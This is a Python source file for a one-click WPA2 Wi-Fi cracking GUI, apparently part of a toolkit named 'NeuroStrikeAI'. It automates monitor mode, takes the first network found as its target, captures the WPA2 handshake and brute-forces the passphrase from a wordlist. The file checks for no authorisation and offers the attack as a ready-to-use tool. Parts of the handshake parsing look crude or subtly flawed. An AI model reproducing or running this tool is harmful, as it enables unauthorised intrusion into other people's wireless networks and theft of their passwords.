# AutoCracker GUI with integrated multithreaded WPA2 brute-force
# Requires: scapy, PyQt6, hashlib, hmac

import os, subprocess, time, csv, threading, hashlib, hmac
from binascii import a2b_hex
from PyQt6.QtWidgets import QWidget, QVBoxLayout, QLabel, QPushButton, QTextEdit, QProgressBar, QMessageBox
from PyQt6.QtGui import QFont
from PyQt6.QtCore import QThread, pyqtSignal
from scapy.all import rdpcap, EAPOL, Dot11Beacon, Dot11Elt

# Configuration
INTERFACE = "wlan0"
MON_INTERFACE = "wlan0mon"
CAP_DIR = os.path.expanduser("~/NeuroStrikeAI/handshakes")
CAP_FILE = os.path.join(CAP_DIR, "capture.cap")
WORDLIST = "/usr/share/wordlists/rockyou.txt"
MAX_THREADS = 8

class FullAutoCracker(QThread):
    output_signal = pyqtSignal(str)
    done_signal = pyqtSignal(bool)

    def run(self):
        try:
            os.makedirs(CAP_DIR, exist_ok=True)
            self.emit(" Enabling monitor mode...")
            subprocess.run(["sudo", "airmon-ng", "start", INTERFACE], check=True)

            self.emit(" Scanning WiFi targets...")
            scan = subprocess.Popen([
                "sudo", "airodump-ng", MON_INTERFACE,
                "--output-format", "csv", "-w", "/tmp/scan"
            ], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            time.sleep(10)
            subprocess.run(["sudo", "pkill", "airodump-ng"]);

            ssid, bssid, channel = self.select_target("/tmp/scan-01.csv")
            if not ssid:
                self.emit(" No target found.")
                self.done_signal.emit(False)
                return
            self.emit(f" Target: {ssid} ({bssid}) on CH {channel}")

            self.emit(" Capturing handshake...")
            cap_proc = subprocess.Popen([
                "sudo", "airodump-ng", "-c", channel,
                "--bssid", bssid, "-w", os.path.join(CAP_DIR, "capture"),
                MON_INTERFACE
            ], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            time.sleep(10)
            cap_proc.terminate()

            self.emit(" Starting threaded brute-force...")
            hs = self.extract_handshake(CAP_FILE)
            success = self.threaded_crack(hs, WORDLIST, MAX_THREADS)
            self.done_signal.emit(success)
        except Exception as e:
            self.emit(f" Error: {e}")
            self.done_signal.emit(False)
        finally:
            subprocess.run(["sudo", "airmon-ng", "stop", MON_INTERFACE], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    def emit(self, msg):
        self.output_signal.emit(msg)

    def select_target(self, csvfile):
        try:
            with open(csvfile, encoding='utf-8', errors='ignore') as f:
                reader = csv.reader(f)
                for row in reader:
                    if len(row) >= 14 and row[0] != 'BSSID':
                        return row[13].strip(), row[0].strip(), row[3].strip()
        except:
            pass
        return None, None, None

    def extract_handshake(self, path):
        packets = rdpcap(path)
        data = {'ssid':None,'ap_mac':None,'client_mac':None,'anonce':None,'snonce':None,'mic':None,'eapol':None}
        for pkt in packets:
            if pkt.haslayer(Dot11Beacon) and not data['ssid']:
                data['ssid'] = pkt[Dot11Elt].info.decode()
                data['ap_mac'] = pkt.addr2
            if pkt.haslayer(EAPOL):
                raw = bytes(pkt[EAPOL])
                if not data['client_mac']:
                    data['client_mac'] = pkt.addr1 if pkt.addr1 != data['ap_mac'] else pkt.addr2
                data['eapol'] = raw
                data['mic'] = raw[81:97]
                if not data['anonce']:
                    data['anonce'] = raw[13:45]
                else:
                    data['snonce'] = raw[13:45]
        return data

    def custom_prf512(self, key, A, B):
        blen = 64; i=0; R=b''
        while i <= ((blen*8+159)//160):
            R += hmac.new(key, A + b'\x00' + B + bytes([i]), hashlib.sha1).digest(); i+=1
        return R[:blen]

    def check_password(self, word, hs):
        passphrase = word.strip().encode()
        ssid = hs['ssid'].encode()
        A = b"Pairwise key expansion"
        B = a2b_hex(hs['ap_mac'].replace(":", "")) + a2b_hex(hs['client_mac'].replace(":", "")) + hs['anonce'] + hs['snonce']
        pmk = hashlib.pbkdf2_hmac('sha1', passphrase, ssid, 4096, 32)
        ptk = self.custom_prf512(pmk, A, B)
        mic = hmac.new(ptk[:16], hs['eapol'][:81] + b'\x00'*16 + hs['eapol'][97:], hashlib.sha1).digest()[:16]
        return mic == hs['mic']

    def threaded_crack(self, hs, wordlist, max_threads):
        self.found=False; self.password=None
        def worker(w):
            if self.found: return
            if self.check_password(w, hs):
                self.found=True; self.password=w.strip()
                self.emit(f" Password: {self.password}")
        with open(wordlist, 'r', encoding='utf-8', errors='ignore') as f:
            words=f.readlines()
        threads=[]
        for w in words:
            if self.found: break
            t=threading.Thread(target=worker, args=(w,))
            t.start(); threads.append(t)
            if len(threads)>=max_threads:
                for t in threads: t.join()
                threads=[]
        for t in threads: t.join()
        return self.found

class AutoWiFiCrackerTab(QWidget):
    def __init__(self):
        super().__init__(); self.layout=QVBoxLayout(self)
        title=QLabel(" One-Click Auto WiFi Cracker"); title.setFont(QFont("Courier",16)); title.setStyleSheet("color: lime;")
        self.layout.addWidget(title)
        self.attack_btn=QPushButton(" Start Attack"); self.attack_btn.clicked.connect(self.run_attack)
        self.layout.addWidget(self.attack_btn)
        self.output=QTextEdit(); self.output.setReadOnly(True)
        self.output.setStyleSheet("color: lime; background-color: black; font-family: Courier;")
        self.layout.addWidget(self.output)
        self.progress=QProgressBar(); self.progress.setMaximum(0); self.progress.setVisible(False)
        self.layout.addWidget(self.progress)

    def run_attack(self):
        self.output.append(" Launching attack..."); self.progress.setVisible(True)
        self.thread=FullAutoCracker()
        self.thread.output_signal.connect(self.output.append)
        self.thread.done_signal.connect(self.finish_attack)
        self.thread.start()

    def finish_attack(self, success):
        self.progress.setVisible(False)
        if success:
            self.output.append(" Attack complete!")
            QMessageBox.information(self, "Success", "WiFi password cracked!")
        else:
            self.output.append(" Attack failed.")
            QMessageBox.warning(self, "Failure", "Could not crack WiFi.")
